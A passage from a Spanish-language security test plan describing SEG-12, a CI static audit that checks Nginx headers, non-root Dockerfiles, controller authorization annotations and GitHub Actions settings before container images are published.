| **Mitigación Recomendada** | Corregir hallazgos confirmados (cabeceras Nginx, CSP, cookies) y conservar archivo de reglas/exclusiones de falsos positivos de ZAP para ejecuciones periódicas. |

---

## SEG-12 — Auditoría Estática de Hardening y Puerta de Seguridad para CI/CD

| Campo | Detalle |
| :--- | :--- |
| **ID y Nombre** | **SEG-12** — Verificación Continua de Reglas de Hardening (Quality Gate S6) |
| **Fase y Severidad Potencial** | **S6** · Severidad potencial: **Alta (Gobernanza DevSecOps)** |
| **Objetivo y Riesgo OWASP** | Validar de forma rápida, determinista y sin levantar contenedores el cumplimiento de controles mínimos de seguridad en código, Dockerfiles, Nginx y workflows CI antes de publicar imágenes. <br>**OWASP:** `A05:2021 — Security Misconfiguration` · `A08:2021 — Software and Data Integrity Failures`. |
| **Activos / Archivos Evaluados** | - [`app-sga/nginx.conf`](../../app-sga/nginx.conf), [`app-b2b/nginx.conf`](../../app-b2b/nginx.conf), [`app-landing/nginx.conf`](../../app-landing/nginx.conf)<br>- [`backend-sga/Dockerfile`](../../backend-sga/Dockerfile), `app-*/Dockerfile`<br>- [`backend-sga/src/main/java/pe/sga/config/SecurityConfig.java`](../../backend-sga/src/main/java/pe/sga/config/SecurityConfig.java), [`SecurityRoles.java`](../../backend-sga/src/main/java/pe/sga/config/SecurityRoles.java), [`application.properties`](../../backend-sga/src/main/resources/application.properties)<br>- [`.github/workflows/docker-publish.yml`](../../.github/workflows/docker-publish.yml) |
| **Precondiciones y Herramientas** | Solo Python 3 y acceso al árbol del repositorio (modo offline/CI). <br>**Script:** [`seg12_auditoria_ci_estatica.py`](../../utilities/seguridad/seg12_auditoria_ci_estatica.py) · **Integración:** GitHub Actions (`docker-publish.yml`). |
| **Procedimiento / Payloads** | Comprobar automáticamente:<br>1. Presencia de directivas de seguridad en los 3 `nginx.conf` (`X-Content-Type-Options`, `X-Frame-Options`, `Content-Security-Policy`, `server_tokens off`).<br>2. Usuario no-root (`USER`) en Dockerfiles y ausencia de `--privileged` / `user: "0:0"` injustificado.<br>3. Controladores REST en `pe.sga.controller` con anotaciones `@PreAuthorize` o exclusión explícita documentada.<br>4. Ausencia de `actions/checkout` con `persist-credentials: true`, fijación de versiones de acciones y pasos SCA/Secretos en CI. |
| **Criterio de Aceptación** | **Seguro:** Código de salida `0` sin fallos críticos de hardening (`PASS` en controles bloqueantes de CI).<br>**Vulnerable:** Controles críticos incumplidos (ej. ausencia total de cabeceras de seguridad en Nginx, fallbacks de secretos inseguros o Dockerfiles ejecutando como `root`). |
| **Mitigación Recomendada** | Añadir un job `security-gate` en [`.github/workflows/docker-publish.yml`](../../.github/workflows/docker-publish.yml) previo a `build-and-push` que ejecute `seg02`, `seg12` y `trivy` bloqueando la publicación en GHCR ante hallazgos críticos. |
